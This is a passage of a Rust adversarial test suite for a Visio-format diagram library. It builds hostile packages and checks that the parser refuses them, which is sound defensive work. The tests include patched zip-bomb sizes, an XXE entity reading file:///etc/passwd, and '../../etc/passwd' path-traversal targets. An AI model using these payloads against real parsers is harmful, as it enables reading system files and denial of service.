//! Officina Diagram adversarial & round-trip verification corpus
//! (docs/spec/officina-diagram.md §4.3, §8, §9 D3).
//!
//!   cargo run --release --example corpus_diagram -- --adversarial [DIR ...]
//!
//! Runs hostile-input tests (zip bombs, XML DTD/XXE, cyclic StyleSheets and
//! BackPages, degree-99 NURBS, NaN/Inf cells, >32 nested groups, oversized
//! formulas/text/opaque bags/inert parts, OPC path traversal `../`, truncated
//! ZIP/XML, corrupt `.odiagram`/`.ostencil`), full `.vsdx`/`.vssx`/`.vstx`/
//! `.vsdm`/`.vssm`/`.vstm` round-trip fidelity checks, and optional directory
//! sweeps of real Visio packages. Any panic, timeout, or failed assertion
//! exits non-zero.

use std::collections::BTreeMap;
use std::io::Read as _;
use std::panic::{catch_unwind, AssertUnwindSafe};
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use officina_convert::cfb;
use officina_convert::d2;
use officina_convert::dot;
use officina_convert::drawio;
use officina_convert::excalidraw;
use officina_convert::launch;
use officina_convert::mermaid;
use officina_convert::odg;
use officina_convert::plantuml;
use officina_convert::shape_data::{
    self, CsvOptions, MAX_CSV_BYTES, MAX_CSV_COLS, MAX_CSV_ROWS, MAX_EXPORT_BYTES,
};
use officina_convert::svg;
use officina_convert::vdx;
use officina_convert::vsd;
use officina_convert::vsdx::{self, VsdxKind};
use officina_convert::zip::{Archive, ZipWriter};
use officina_core::history::Op;
use officina_diagram::code_export::export_plantuml;
use officina_diagram::containers::lower_data_graphic;
use officina_diagram::dimension::{create_dimension_line_ops, DimensionKind, DimensionUnit};
use officina_diagram::draw::{draw_page, DrawOptions};
use officina_diagram::geom::{apply, lower_shape_geoms, shape_to_parent, PathStep, IDENTITY};
use officina_diagram::model::*;
use officina_diagram::native::{read_diagram, read_stencil, write_diagram, write_stencil};
use officina_diagram::routing::{manual_waypoints, route_connector, RouteOptions};
use officina_diagram::shapesheet::{recalc_page, resolve_cell, resolve_geoms, resolve_shape_fields};
use officina_diagram::svg::write_page_svg;
use officina_diagram::units::Unit;
use officina_text::layout::{Fonts, Glyph};
use officina_text::model::CharFormat;

struct StubFonts;

impl Fonts for StubFonts {
    fn shape(&self, text: &str, f: &CharFormat) -> Vec<Glyph> {
        let adv = (officina_text::layout::size_lu(f) * 6 / 10).max(1);
        text.char_indices()
            .map(|(i, _)| Glyph {
                face: 0,
                id: 1,
                adv,
                dx: 0,
                dy: 0,
                cluster: i as u32,
                fmt: 0,
            })
            .collect()
    }

    fn metrics(&self, f: &CharFormat) -> (i64, i64, i64) {
        let sz = officina_text::layout::size_lu(f).max(1);
        (sz * 8 / 10, sz * 2 / 10, sz * 12 / 10)
    }
}

const MAX_FILE_BYTES: u64 = 128 << 20;
const CASE_TIMEOUT: Duration = Duration::from_secs(10);

struct Runner {
    passed: usize,
    failed: usize,
}

impl Runner {
    fn new() -> Self {
        Self { passed: 0, failed: 0 }
    }

    fn run(&mut self, name: &str, f: impl FnOnce() -> Result<(), String>) {
        let t0 = Instant::now();
        let res = catch_unwind(AssertUnwindSafe(f));
        let elapsed = t0.elapsed();
        match res {
            Ok(Ok(())) if elapsed <= CASE_TIMEOUT => {
                self.passed += 1;
                println!("  [PASS] {name} ({:.1} ms)", elapsed.as_secs_f64() * 1000.0);
            }
            Ok(Ok(())) => {
                self.failed += 1;
                eprintln!("  [FAIL] {name}: exceeded timeout ({:.2}s)", elapsed.as_secs_f64());
            }
            Ok(Err(msg)) => {
                self.failed += 1;
                eprintln!("  [FAIL] {name}: {msg}");
            }
            Err(_) => {
                self.failed += 1;
                eprintln!("  [FAIL] {name}: PANICKED!");
            }
        }
    }
}

fn minimal_pkg(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut zw = ZipWriter::new(Vec::new());
    for (name, data) in entries {
        let _ = zw.add(name, data);
    }
    zw.finish().unwrap_or_default()
}

fn wrap_single_page(doc_xml: &str, page_xml: &str, pages_xml: Option<&str>) -> Vec<u8> {
    let pages = pages_xml.unwrap_or(
        r#"<?xml version="1.0" encoding="UTF-8"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><PageSheet><Cell N="PageWidth" V="8.5"/><Cell N="PageHeight" V="11"/></PageSheet><Rel r:id="rId1"/></Page></Pages>"#,
    );
    minimal_pkg(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.main+xml"/></Types>"#,
        ),
        (
            "_rels/.rels",
            br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#,
        ),
        ("visio/document.xml", doc_xml.as_bytes()),
        (
            "visio/_rels/document.xml.rels",
            br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/></Relationships>"#,
        ),
        ("visio/pages/pages.xml", pages.as_bytes()),
        (
            "visio/pages/_rels/pages.xml.rels",
            br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#,
        ),
        ("visio/pages/page1.xml", page_xml.as_bytes()),
    ])
}

/// Crafts a valid ZIP archive, then patches the central directory entry's
/// uncompressed size to simulate a hostile zip bomb ratio (>1000x) or oversized part.
fn patch_zip_uncompressed_size(mut zip: Vec<u8>, target_name: &str, fake_size: u32) -> Vec<u8> {
    const CEN: [u8; 4] = [0x50, 0x4B, 0x01, 0x02];
    let mut i = 0usize;
    while i + 46 <= zip.len() {
        if zip[i..i + 4] == CEN {
            let nlen = u16::from_le_bytes([zip[i + 28], zip[i + 29]]) as usize;
            if i + 46 + nlen <= zip.len() && &zip[i + 46..i + 46 + nlen] == target_name.as_bytes() {
                zip[i + 24..i + 28].copy_from_slice(&fake_size.to_le_bytes());
                break;
            }
        }
        i += 1;
    }
    zip
}

fn tiny_tiff_2x1() -> Vec<u8> {
    let mut b = b"II*\0".to_vec();
    b.extend(8u32.to_le_bytes());
    let entries: [(u16, u16, u32, u32); 9] = [
        (256, 3, 1, 2), (257, 3, 1, 1), (258, 3, 1, 8), (259, 3, 1, 1),
        (262, 3, 1, 2), (273, 4, 1, 0), (277, 3, 1, 3), (278, 3, 1, 1), (279, 4, 1, 6),
    ];
    let data_at = 8 + 2 + entries.len() as u32 * 12 + 4;
    b.extend((entries.len() as u16).to_le_bytes());
    for (tag, ty, n, v) in entries {
        b.extend(tag.to_le_bytes());
        b.extend(ty.to_le_bytes());
        b.extend(n.to_le_bytes());
        let v = if tag == 273 { data_at } else { v };
        if ty == 3 {
            b.extend((v as u16).to_le_bytes());
            b.extend([0, 0]);
        } else {
            b.extend(v.to_le_bytes());
        }
    }
    b.extend(0u32.to_le_bytes());
    b.extend([255, 0, 0, 0, 0, 255]);
    b
}

fn build_rich_diagram() -> Diagram {
    let mut doc = Diagram::new();
    doc.title = "Officina Corpus Fidelity Diagram".into();
    doc.theme.name = "CorpusTheme".into();
    doc.theme.colors[4] = 0x2563EB;
    doc.theme.major_font = "IBM Plex Sans".into();
    doc.theme.minor_font = "IBM Plex Mono".into();

    // 3-channel StyleSheet chain.
    doc.style_sheets.push(StyleSheet {
        id: 1,
        name: "ParentStyle".into(),
        line_style: None,
        fill_style: None,
        text_style: None,
        style: ShapeStyle {
            fill: Some(Fill::Solid(Color::rgb(0xE0, 0xE7, 0xFF))),
            stroke: Some(Stroke { width_pt: 1.5, cap: LineCap::Round, ..Default::default() }),
            ..Default::default()
        },
        cells: BTreeMap::new(),
    });
    doc.style_sheets.push(StyleSheet {
        id: 2,
        name: "ChildStyle".into(),
        line_style: Some(1),
        fill_style: Some(1),
        text_style: Some(1),
        style: ShapeStyle {
            line_style: Some(1),
            fill_style: Some(1),
            text_style: Some(1),
            ..Default::default()
        },
        cells: BTreeMap::new(),
    });

    // Master with Group + child subshape + DataGraphic master.
    let mut mg = Shape::new_rect(1, 0.0, 0.0, 2.0, 1.0);
    mg.kind = ShapeKind::Group;
    mg.children = vec![2];
    let mc = Shape::new_rect(2, 0.1, 0.1, 1.8, 0.8);
    doc.masters.push(Master {
        id: 10,
        name: "ProcessBox".into(),
        prompt: "Flowchart Process".into(),
        unique_id: "{AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE}".into(),
        master_type: MasterType::Normal,
        shapes: vec![mg, mc],
        root_shapes: vec![1],
        icon_png: None,
    });
    doc.masters.push(Master {
        id: 20,
        name: "StatusDG".into(),
        prompt: "Data Graphic".into(),
        unique_id: "{20}".into(),
        master_type: MasterType::DataGraphic,
        shapes: vec![Shape::new_rect(1, 0.0, 0.0, 0.5, 0.5)],
        root_shapes: vec![1],
        icon_png: None,
    });

    // Embedded 1x1 PNG media.
    let png_1x1: Vec<u8> = vec![
        0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D, 0x49, 0x48, 0x44, 0x52,
        0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x02, 0x00, 0x00, 0x00, 0x90, 0x77, 0x53,
        0xDE, 0x00, 0x00, 0x00, 0x0C, 0x49, 0x44, 0x41, 0x54, 0x08, 0xD7, 0x63, 0xF8, 0xCF, 0xC0, 0x00,
        0x00, 0x03, 0x01, 0x01, 0x00, 0x18, 0xDD, 0x8D, 0xB0, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4E,
        0x44, 0xAE, 0x42, 0x60, 0x82,
    ];
    let media_id = doc.add_media("image/png", png_1x1, 1, 1).unwrap_or(1);

    // Background page.
    let mut bg = Page::new(2, "WatermarkBG");
    bg.is_background = true;
    bg.add_shape(Shape::new_rect(100, 0.5, 0.5, 10.0, 7.5));

    // Main foreground page.
    let mut page = Page::new(1, "Architecture");
    page.width_in = 14.0;
    page.height_in = 10.0;
    page.back_page = Some(2);
    page.layers.push(Layer { id: 0, name: "Compute".into(), color: Some(0x1D4ED8), ..Default::default() });
    page.layers.push(Layer { id: 1, name: "Connectors".into(), lock: true, ..Default::default() });

    // Rich shape exercising formulas, all geometry types, Shape Data, hyperlinks, text, opaque bags.
    let mut s1 = Shape::new_rect(1, 1.0, 5.0, 2.5, 1.5);
    s1.name = "IngestNode".into();
    s1.master_id = Some(10);
    s1.style.fill_style = Some(2);
    s1.style.line_style = Some(2);
    s1.style.text_style = Some(2);
    s1.layer_members = vec![0];
    s1.cells.insert("Width".into(), Cell::formula(2.5, Unit::Mm, "GUARD(2.5 in)"));
    s1.cells.insert("Height".into(), Cell {
        val: CellVal::Num(1.5),
        unit: Unit::In,
        formula: Some("No Formula".into()),
        del: false,
        err: None,
    });
    s1.cells.insert("Angle".into(), Cell {
        val: CellVal::Num(0.0),
        unit: Unit::Deg,
        formula: Some("Inh".into()),
        del: false,
        err: None,
    });
    s1.cells.insert("User.tier".into(), Cell::str("frontend"));
    s1.opaque_cells.insert("OpaqueDirect".into(), Cell::str("roundtrip-ok"));
    s1.opaque_sections.push(OpaqueSection {
        name: "ActionTag".into(),
        ix: None,
        rows: vec![OpaqueRow {
            ix: None,
            name: Some("Tag1".into()),
            row_type: None,
            del: false,
            cells: BTreeMap::from([("TagName".into(), Cell::str("Reviewed"))]),
        }],
    });
    s1.properties.push(ShapeProperty {
        name: "Cost".into(),
        label: "Monthly Cost".into(),
        prop_type: PropType::Currency,
        value: "420.00".into(),
        format: "$#,##0.00".into(),
        ..Default::default()
    });
    s1.hyperlinks.push(Hyperlink {
        name: "Dashboard".into(),
        description: "Metrics".into(),
        address: "https://metrics.example.org".into(),
        new_window: true,
        ..Default::default()
    });
    s1.data_graphic = Some(DataGraphic { master_id: Some(20), rules: Vec::new() });
    s1.structure = Structure {
        kind: StructureKind::Container { margin_in: 0.3, lock_membership: false },
        members: vec![2],
        relationships: Some("SUM(DEPENDSON(1,Sheet.2!SheetRef()))".into()),
    };
    s1.text = ShapeText {
        runs: vec![
            TextRun { text: "Ingest ".into(), char_ix: 0, para_ix: 0, field_ix: None },
            TextRun { text: "Service".into(), char_ix: 1, para_ix: 0, field_ix: None },
            TextRun { text: "1".into(), char_ix: 1, para_ix: 0, field_ix: Some(0) },
        ],
        char_styles: vec![
            CharStyle { ix: 0, font: "IBM Plex Sans".into(), size_pt: 12.0, bold: true, ..Default::default() },
            CharStyle { ix: 1, font: "IBM Plex Mono".into(), size_pt: 10.0, italic: true, ..Default::default() },
        ],
        para_styles: vec![ParaStyle { ix: 0, align: HAlign::Center, ..Default::default() }],
        tabs: vec![TabStop { pos_in: 0.75, align: HAlign::Left }],
        fields: vec![TextField { ix: 0, formula: "PAGENUMBER()".into(), format: "".into(), cached: "1".into() }],
        xform: Some(TextTransform { pin_x: 1.25, pin_y: 0.75, loc_pin_x: 1.25, loc_pin_y: 0.75, width: 2.5, height: 1.5, angle: 0.0 }),
    };
    s1.geoms.push(GeomSection {
        ix: 1,
        no_fill: true,
        rows: vec![
            GeomRow::MoveTo { x: 0.0, y: 0.0 },
            GeomRow::LineTo { x: 0.5, y: 0.0 },
            GeomRow::ArcTo { x: 1.0, y: 0.0, a: 0.2 },
            GeomRow::EllipticalArcTo { x: 1.5, y: 0.2, a: 1.25, b: 0.3, c: 0.0, d: 1.5 },
            GeomRow::RelEllipticalArcTo { x: 0.8, y: 0.4, a: 0.7, b: 0.5, c: 0.1, d: 1.2 },
            GeomRow::RelCubBezTo { x: 0.9, y: 0.6, a: 0.82, b: 0.45, c: 0.88, d: 0.55 },
            GeomRow::RelQuadBezTo { x: 1.0, y: 0.8, a: 0.95, b: 0.7 },
            GeomRow::PolylineTo { x: 2.0, y: 0.8, x_rel: true, y_rel: true, pts: vec![(0.4, 0.5), (0.6, 0.7)] },
            GeomRow::NurbsTo {
                x: 2.5,
                y: 1.5,
                a: 1.0,
                b: 1.0,
                c: 0.0,
                d: 1.0,
                degree: 3,
                x_rel: false,
                y_rel: false,
                pts: vec![
                    NurbsPoint { x: 2.1, y: 1.0, knot: 0.33, weight: 1.0 },
                    NurbsPoint { x: 2.3, y: 1.3, knot: 0.66, weight: 1.0 },
                ],
            },
            GeomRow::SplineStart { x: 0.1, y: 0.2, a: 0.0, b: 0.0, c: 0.5, d: 2 },
            GeomRow::SplineKnot { x: 0.4, y: 0.6, a: 1.0 },
            GeomRow::Ellipse { x: 1.25, y: 0.75, a: 1.5, b: 0.75, c: 1.25, d: 1.0 },
            GeomRow::InfiniteLine { x: 0.0, y: 0.0, a: 1.0, b: 1.0 },
        ],
        ..Default::default()
    });

    // Group with MasterShape child propagation + Foreign media shape.
    let mut grp = Shape::new_rect(2, 5.0, 5.0, 2.0, 1.5);
    grp.kind = ShapeKind::Group;
    grp.master_id = Some(10);
    grp.children = vec![3];
    let mut sub = Shape::new_rect(3, 0.1, 0.1, 1.8, 0.8);
    sub.master_shape_id = Some(2);

    let mut pic = Shape::new_rect(4, 9.0, 5.0, 1.0, 1.0);
    pic.kind = ShapeKind::Foreign { media: Some(media_id) };

    let mut conn = Shape::new_connector(5, 3.5, 5.75, 5.0, 5.75);
    conn.layer_members = vec![1];

    page.add_shape(s1);
    page.add_shape(grp);
    page.shapes.push(sub);
    page.shapes.sort_by_key(|s| s.id);
    page.add_shape(pic);
    page.add_shape(conn);

    page.connects.push(Connect {
        from_sheet: 5,
        from_cell: "BeginX".into(),
        from_part: FROM_PART_BEGIN,
        to_sheet: 1,
        to_cell: "Connections.X1".into(),
        to_part: TO_PART_CONNECTION_BASE + 1,
    });
    page.connects.push(Connect {
        from_sheet: 5,
        from_cell: "EndX".into(),
        from_part: FROM_PART_END,
        to_sheet: 2,
        to_cell: "PinX".into(),
        to_part: TO_PART_WHOLE_SHAPE,
    });

    doc.pages = vec![page, bg];

    // Inert OPC parts (VBA, OLE, external data, windows.xml, comments.xml).
    doc.opaque_parts.push(OpaquePart {
        path: "visio/vbaProject.bin".into(),
        content_type: vsdx::CT_VBA.into(),
        data: b"INERT-VBA-BINARY-PAYLOAD-9876543210".to_vec(),
    });
    doc.opaque_parts.push(OpaquePart {
        path: "visio/embeddings/oleObject1.bin".into(),
        content_type: "application/vnd.openxmlformats-officedocument.oleObject".into(),
        data: b"INERT-OLE-EMBEDDING".to_vec(),
    });
    doc.opaque_parts.push(OpaquePart {
        path: "visio/data/connections.xml".into(),
        content_type: "application/vnd.ms-visio.connections+xml".into(),
        data: b"<DataConnections/>".to_vec(),
    });
    doc.opaque_parts.push(OpaquePart {
        path: "visio/windows.xml".into(),
        content_type: vsdx::CT_WINDOWS.into(),
        data: br#"<?xml version="1.0"?><Windows xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#.to_vec(),
    });
    doc.opaque_parts.push(OpaquePart {
        path: "visio/comments.xml".into(),
        content_type: vsdx::CT_COMMENTS.into(),
        data: br#"<?xml version="1.0"?><Comments xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#.to_vec(),
    });

    doc
}

fn run_adversarial_suite(r: &mut Runner) {
    println!("=== Adversarial & Security Gate (VSDX / VSSX / VSTX / VSDM / .odiagram) ===");

    // 1. Zip bomb (compression ratio > 1000)
    r.run("zip-bomb-ratio", || {
        let base = minimal_pkg(&[("visio/document.xml", b"<VisioDocument/>")]);
        let bomb = patch_zip_uncompressed_size(base, "visio/document.xml", 100_000_000);
        if vsdx::read(&bomb).is_ok() {
            return Err("zip bomb with >1000x ratio was accepted".into());
        }
        Ok(())
    });

    // 2. Zip bomb (lying declared size vs actual stream)
    r.run("zip-lying-size", || {
        let base = minimal_pkg(&[("visio/document.xml", &vec![b' '; 8192])]);
        let lying = patch_zip_uncompressed_size(base, "visio/document.xml", 100);
        if vsdx::read(&lying).is_ok() {
            return Err("zip with lying declared size was accepted".into());
        }
        Ok(())
    });

    // 3. XML DTD / XXE / Billion Laughs in every OPC XML part
    r.run("xml-dtd-xxe-refused", || {
        let dtd = r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>"#;
        let cases = [
            minimal_pkg(&[("[Content_Types].xml", format!("{dtd}<Types/>").as_bytes())]),
            minimal_pkg(&[("_rels/.rels", format!("{dtd}<Relationships/>").as_bytes())]),
            wrap_single_page(&format!("{dtd}<VisioDocument xmlns=\"http://schemas.microsoft.com/office/visio/2012/main\"/>"), "<PageContents/>", None),
            wrap_single_page(
                r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
                &format!("{dtd}<PageContents xmlns=\"http://schemas.microsoft.com/office/visio/2012/main\"/>"),
                None,
            ),
        ];
        for (i, c) in cases.iter().enumerate() {
            if vsdx::read(c).is_ok() {
                return Err(format!("DTD case {i} was not refused"));
            }
        }
        Ok(())
    });

    // 4. Cyclic StyleSheets (3 channels + >32 chain)
    r.run("cyclic-stylesheets-broken", || {
        let mut ss_xml = String::from(r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"><StyleSheets>"#);
        ss_xml.push_str(r#"<StyleSheet ID="1" LineStyle="2" FillStyle="1" TextStyle="2"/>"#);
        ss_xml.push_str(r#"<StyleSheet ID="2" LineStyle="1" FillStyle="2" TextStyle="1"/>"#);
        for i in 10..55 {
            ss_xml.push_str(&format!(r#"<StyleSheet ID="{i}" LineStyle="{}"/>"#, i + 1));
        }
        ss_xml.push_str("</StyleSheets></VisioDocument>");
        let pkg = wrap_single_page(&ss_xml, r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#, None);
        let (doc, loaded) = vsdx::read(&pkg).map_err(|e| format!("failed: {e}"))?;
        if doc.style_sheet(1).and_then(|s| s.line_style).is_some() {
            return Err("cyclic LineStyle was not broken".into());
        }
        if !loaded.report.lines().iter().any(|l| l.contains("StyleSheet")) {
            return Err("missing Report note for cyclic StyleSheet".into());
        }
        Ok(())
    });

    // 5. Cyclic BackPages (self + mutual + deep >32)
    r.run("cyclic-backpages-broken", || {
        let mut pages = String::from(r#"<?xml version="1.0"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main">"#);
        pages.push_str(r#"<Page ID="1" Name="Self" Background="1" BackPage="1"/>"#);
        pages.push_str(r#"<Page ID="2" Name="A" Background="1" BackPage="3"/>"#);
        pages.push_str(r#"<Page ID="3" Name="B" Background="1" BackPage="2"/>"#);
        pages.push_str("</Pages>");
        let pkg = wrap_single_page(
            r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            Some(&pages),
        );
        let (doc, loaded) = vsdx::read(&pkg).map_err(|e| format!("failed: {e}"))?;
        if doc.pages.iter().any(|p| p.back_page.is_some()) {
            return Err("cyclic BackPage was not broken".into());
        }
        if !loaded.report.lines().iter().any(|l| l.contains("BackPage")) {
            return Err("missing Report note for cyclic BackPage".into());
        }
        Ok(())
    });

    // 6. Degree-99 NURBS, negative weights, non-monotonic knots, degree-99 SplineStart
    r.run("degree-99-nurbs-and-spline-rejected", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let bad_pages = [
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Section N="Geometry" IX="0"><Row T="MoveTo" IX="1"><Cell N="X" V="0"/><Cell N="Y" V="0"/></Row><Row T="NURBSTo" IX="2"><Cell N="X" V="1"/><Cell N="Y" V="1"/><Cell N="A" V="1"/><Cell N="B" V="1"/><Cell N="C" V="0"/><Cell N="D" V="1"/><Cell N="E" V="0" F="NURBS(1,99,0,0,0.5,0.5,0.5,1)"/></Row></Section></Shape></Shapes></PageContents>"#,
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Section N="Geometry" IX="0"><Row T="MoveTo" IX="1"><Cell N="X" V="0"/><Cell N="Y" V="0"/></Row><Row T="NURBSTo" IX="2"><Cell N="X" V="1"/><Cell N="Y" V="1"/><Cell N="A" V="1"/><Cell N="B" V="-1"/><Cell N="C" V="0"/><Cell N="D" V="1"/><Cell N="E" V="0" F="NURBS(1,3,0,0,0.5,0.5,0.5,1)"/></Row></Section></Shape></Shapes></PageContents>"#,
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Section N="Geometry" IX="0"><Row T="SplineStart" IX="1"><Cell N="X" V="0"/><Cell N="Y" V="0"/><Cell N="A" V="0"/><Cell N="B" V="0"/><Cell N="C" V="1"/><Cell N="D" V="99"/></Row></Section></Shape></Shapes></PageContents>"#,
        ];
        for (i, p) in bad_pages.iter().enumerate() {
            let pkg = wrap_single_page(doc_xml, p, None);
            if vsdx::read(&pkg).is_ok() {
                return Err(format!("malformed curve case {i} was accepted"));
            }
        }
        Ok(())
    });

    // 7. NaN / Inf / -Inf cells rejected
    r.run("nan-inf-cells-rejected", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        for bad in ["NaN", "Inf", "-Inf", "Infinity", "-Infinity", "1e9999"] {
            let page_xml = format!(
                r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Cell N="PinX" V="{bad}"/></Shape></Shapes></PageContents>"#
            );
            let pkg = wrap_single_page(doc_xml, &page_xml, None);
            if vsdx::read(&pkg).is_ok() {
                return Err(format!("non-finite cell value '{bad}' was accepted"));
            }
        }
        Ok(())
    });

    // 8. Deeply nested groups (>32)
    r.run("deep-group-nesting-rejected", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let mut page_xml = String::from(r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>"#);
        let depth = 40;
        for i in 1..=depth {
            page_xml.push_str(&format!(r#"<Shape ID="{i}" Type="Group"><Shapes>"#));
        }
        for _ in 1..=depth {
            page_xml.push_str("</Shapes></Shape>");
        }
        page_xml.push_str("</Shapes></PageContents>");
        let pkg = wrap_single_page(doc_xml, &page_xml, None);
        if vsdx::read(&pkg).is_ok() {
            return Err("40-deep nested groups were accepted".into());
        }
        Ok(())
    });

    // 9. Oversized formula (>4096 bytes) & oversized text (>256 KiB)
    r.run("oversized-formula-and-text-rejected", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let big_f = "1+".repeat(2500) + "1";
        let p1 = format!(
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Cell N="PinX" V="1" F="{big_f}"/></Shape></Shapes></PageContents>"#
        );
        if vsdx::read(&wrap_single_page(doc_xml, &p1, None)).is_ok() {
            return Err("oversized formula was accepted".into());
        }
        let big_t = "A".repeat(300 * 1024);
        let p2 = format!(
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Text>{big_t}</Text></Shape></Shapes></PageContents>"#
        );
        if vsdx::read(&wrap_single_page(doc_xml, &p2, None)).is_ok() {
            return Err("oversized shape text was accepted".into());
        }
        Ok(())
    });

    // 10. Oversized opaque bags & oversized inert OPC part (>64 MiB)
    r.run("oversized-opaque-bags-and-parts-bounded", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let mut p = String::from(r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1">"#);
        let payload = "X".repeat(1000);
        for i in 0..1200 {
            p.push_str(&format!(r#"<Cell N="UnknownCell{i}" V="{payload}" U="STR"/>"#));
        }
        p.push_str("</Shape></Shapes></PageContents>");
        let pkg = wrap_single_page(doc_xml, &p, None);
        let (doc, loaded) = vsdx::read(&pkg).map_err(|e| format!("unexpected err: {e}"))?;
        let sh = doc.pages[0].shape(1).ok_or("missing shape 1")?;
        if sh.opaque_cells.len() > MAX_OPAQUE_CELLS_PER_SHAPE {
            return Err("opaque_cells exceeded MAX_OPAQUE_CELLS_PER_SHAPE".into());
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("missing Kind::Dropped report note for excess opaque cells".into());
        }
        // Native round-trip must also succeed on the bounded shape!
        let native = write_diagram(&doc, None).map_err(|e| format!("write_diagram: {e}"))?;
        let _ = read_diagram(&native).map_err(|e| format!("read_diagram: {e}"))?;

        // Inert part with declared size > 64 MiB (incompressible 128 KiB stored so ratio ~540 < 1000;
        // ZIP open accepts the header and vsdx drops the part before inflating).
        let mut x: u32 = 0x1234_5678;
        let big_incompressible: Vec<u8> = (0..131_072)
            .map(|_| {
                x ^= x << 13;
                x ^= x >> 17;
                x ^= x << 5;
                (x >> 24) as u8
            })
            .collect();
        let base = minimal_pkg(&[
            ("[Content_Types].xml", br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>"#),
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", doc_xml.as_bytes()),
            ("visio/embeddings/huge.bin", &big_incompressible),
        ]);
        let oversized = patch_zip_uncompressed_size(base, "visio/embeddings/huge.bin", 66 << 20);
        let (doc2, loaded2) = vsdx::read(&oversized).map_err(|e| format!("oversized opaque part failed: {e}"))?;
        if doc2.opaque_parts.iter().any(|op| op.path == "visio/embeddings/huge.bin") {
            return Err("66 MiB opaque part was not dropped".into());
        }
        if !loaded2.report.lines().iter().any(|l| l.starts_with("dropped\t") && l.contains("64 MiB")) {
            return Err("missing Kind::Dropped report for >64 MiB opaque part".into());
        }
        Ok(())
    });

    // 11. Path traversal OPC targets (`../`) and traversal ZIP entry names
    r.run("opc-path-traversal-refused", || {
        let rel_trav = minimal_pkg(&[(
            "_rels/.rels",
            br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="../../etc/passwd"/></Relationships>"#,
        )]);
        if vsdx::read(&rel_trav).is_ok() {
            return Err("root rels path traversal accepted".into());
        }

        let page_trav = minimal_pkg(&[
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#),
